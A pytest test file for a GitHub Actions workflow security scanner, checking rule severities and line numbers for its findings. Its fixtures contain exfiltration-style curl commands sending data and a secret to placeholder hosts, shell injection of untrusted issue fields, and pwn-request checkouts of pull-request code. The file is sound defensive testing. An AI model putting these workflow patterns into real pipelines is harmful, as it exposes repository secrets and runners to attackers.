"""Severity, line and message details for individual rules."""

import pytest

from ghascanner.rules import RULES, classify_ref
from ghascanner.scanner import scan

PERMS = "permissions:\n  contents: read\n"


def findings(write_wf, text, rule=None):
    res = scan([write_wf(text)])
    return [f for f in res.findings if rule is None or f.rule == rule]


@pytest.mark.parametrize("uses,sev", [
    ("example-org/tool@v1", "medium"), ("example-org/tool@v1.2.3", "medium"), ("example-org/tool@1.0", "medium"),
    ("actions/checkout@v4", "low"), ("github/codeql-action/init@v3", "low"), ("example-org/tool@main", "high"),
    ("example-org/tool@feature/x", "high"), ("example-org/tool", "high"), ("example-org/tool@abc1234", "medium"),
    ("docker://node:20", "medium"), ("example-org/tool@v2-beta", "medium"), ("Actions/Checkout@v4", "low"),
])
def test_classify_ref(uses, sev):
    assert classify_ref(uses)[0] == sev


@pytest.mark.parametrize("uses", ["example-org/tool@" + "0" * 40, "./local", "../up", "$/.github/actions/setup",
                                  "docker://a@sha256:" + "b" * 64, ""])
def test_classify_ref_ok(uses):
    assert classify_ref(uses) is None


def test_uppercase_sha_is_not_full_sha():
    assert classify_ref("example-org/tool@" + "A" * 40) is not None


def test_injection_is_critical_on_privileged_trigger(write_wf):
    fs = findings(write_wf, "on: issues\n" + PERMS + "jobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"
                  "      - run: echo \"${{ github.event.issue.title }}\"\n", "GHA002")
    assert fs[0].severity == "critical" and fs[0].line == 8 and fs[0].job == "a"


def test_injection_is_high_on_pull_request(write_wf):
    fs = findings(write_wf, "on: pull_request\n" + PERMS + "jobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"
                  "      - run: echo \"${{ github.head_ref }}\"\n", "GHA002")
    assert fs[0].severity == "high"


def test_injection_line_inside_block(write_wf):
    fs = findings(write_wf, "on: issues\n" + PERMS + "jobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"
                  "      - name: s\n        run: |\n          echo start\n          echo safe\n"
                  "          echo \"${{ github.event.issue.body }}\"\n", "GHA002")
    assert fs[0].line == 12 and fs[0].step == "s"


def test_two_injections_two_findings(write_wf):
    fs = findings(write_wf, "on: issues\n" + PERMS + "jobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"
                  "      - run: |\n          echo \"${{ github.event.issue.title }}\"\n"
                  "          echo \"${{ github.event.issue.body }}\"\n", "GHA002")
    assert [f.line for f in fs] == [9, 10]


def test_pwn_request_high_when_nothing_runs_after(write_wf):
    fs = findings(write_wf, "on: pull_request_target\n" + PERMS + "jobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"
                  "      - uses: actions/checkout@" + "0" * 40 + "\n        with:\n          persist-credentials: false\n"
                  "          ref: ${{ github.event.pull_request.head.sha }}\n", "GHA001")
    assert fs[0].severity == "high" and fs[0].line == 11


def test_pwn_request_critical_when_code_runs(write_wf):
    fs = findings(write_wf, "on: pull_request_target\n" + PERMS + "jobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"
                  "      - uses: actions/checkout@" + "0" * 40 + "\n        with:\n          persist-credentials: false\n"
                  "          ref: ${{ github.head_ref }}\n      - uses: example-org/build@" + "1" * 40 + "\n", "GHA001")
    assert fs[0].severity == "critical"


def test_missing_permissions_medium_on_privileged(write_wf):
    fs = findings(write_wf, "on: issue_comment\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo\n", "GHA004")
    assert fs[0].severity == "medium"


def test_missing_permissions_only_jobs_without(write_wf):
    fs = findings(write_wf, "on: push\njobs:\n  a:\n    runs-on: x\n    permissions: {}\n    steps:\n      - run: echo\n"
                  "  b:\n    runs-on: x\n    steps:\n      - run: echo\n", "GHA004")
    assert len(fs) == 1 and "jobs: b" in fs[0].message


def test_exfil_message_mentions_host(write_wf):
    fs = findings(write_wf, "on: push\n" + PERMS + "jobs:\n  a:\n    runs-on: x\n    steps:\n"
                  "      - run: curl -d x https://abc.oast.fun.invalid\n", "GHA006")
    assert fs[0].severity == "critical" and "oast.fun" in fs[0].message


def test_exfil_token_unknown_host_is_medium(write_wf):
    fs = findings(write_wf, "on: push\n" + PERMS + "jobs:\n  a:\n    runs-on: x\n    steps:\n"
                  "      - run: |\n          curl -H \"X: ${{ secrets.HOOK }}\" https://hooks.example.invalid\n", "GHA006")
    assert fs[0].severity == "medium"


def test_secret_print_in_composite(tmp_path):
    p = tmp_path / "action.yml"
    p.write_text("name: a\ndescription: b\nruns:\n  using: composite\n  steps:\n    - run: echo ${{ secrets.X }}\n      shell: bash\n")
    assert [f.rule for f in scan([p]).findings] == ["GHA005"]


def test_self_hosted_string_in_matrix_list(write_wf):
    fs = findings(write_wf, "on: pull_request_target\n" + PERMS + "jobs:\n  a:\n    runs-on: [self-hosted, gpu]\n    steps:\n"
                  "      - run: echo\n", "GHA008")
    assert fs and "pull_request_target" in fs[0].message


def test_env_injection_medium_without_artifact(write_wf):
    fs = findings(write_wf, "on: pull_request_target\n" + PERMS + "jobs:\n  a:\n    runs-on: x\n    steps:\n"
                  "      - run: echo \"X=$(date)\" >> $GITHUB_ENV\n", "GHA011")
    assert fs[0].severity == "medium"


def test_env_injection_high_with_gh_run_download(write_wf):
    fs = findings(write_wf, "on: workflow_run\n" + PERMS + "jobs:\n  a:\n    runs-on: x\n    steps:\n"
                  "      - run: gh run download ${{ github.event.workflow_run.id }}\n"
                  "      - run: echo \"X=$(cat x)\" >> ${GITHUB_ENV}\n", "GHA011")
    assert fs[0].severity == "high"


def test_risky_trigger_line(write_wf):
    fs = findings(write_wf, "name: x\non:\n  push:\n  workflow_run:\n    workflows: [a]\n" + PERMS +
                  "jobs:\n  a:\n    runs-on: x\n    steps:\n      - run: echo\n", "GHA014")
    assert fs[0].line == 4


def test_fingerprint_ignores_line_numbers(write_wf):
    body = PERMS + "jobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: example-org/t@v1\n"
    a = scan([write_wf("on: push\n" + body)]).findings[0]
    b = scan([write_wf("name: renamed\n\non: push\n" + body)]).findings[0]
    assert a.line != b.line and a.fingerprint == b.fingerprint


def test_rule_metadata_complete():
    for rid, r in RULES.items():
        assert rid == r.id and r.title and r.description and r.fix and r.help_url.startswith("https://")
        assert r.severity in ("low", "medium", "high", "critical")


def test_rule_ids_sequential():
    assert list(RULES) == [f"GHA{i:03d}" for i in range(15)]


def test_findings_sorted_by_severity(write_wf):
    res = scan([write_wf("on: issues\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: actions/checkout@v4\n"
                         "      - run: echo \"${{ github.event.issue.title }}\"\n")])
    ranks = ["critical", "high", "medium", "low", "info"]
    assert [ranks.index(f.severity) for f in res.findings] == sorted(ranks.index(f.severity) for f in res.findings)
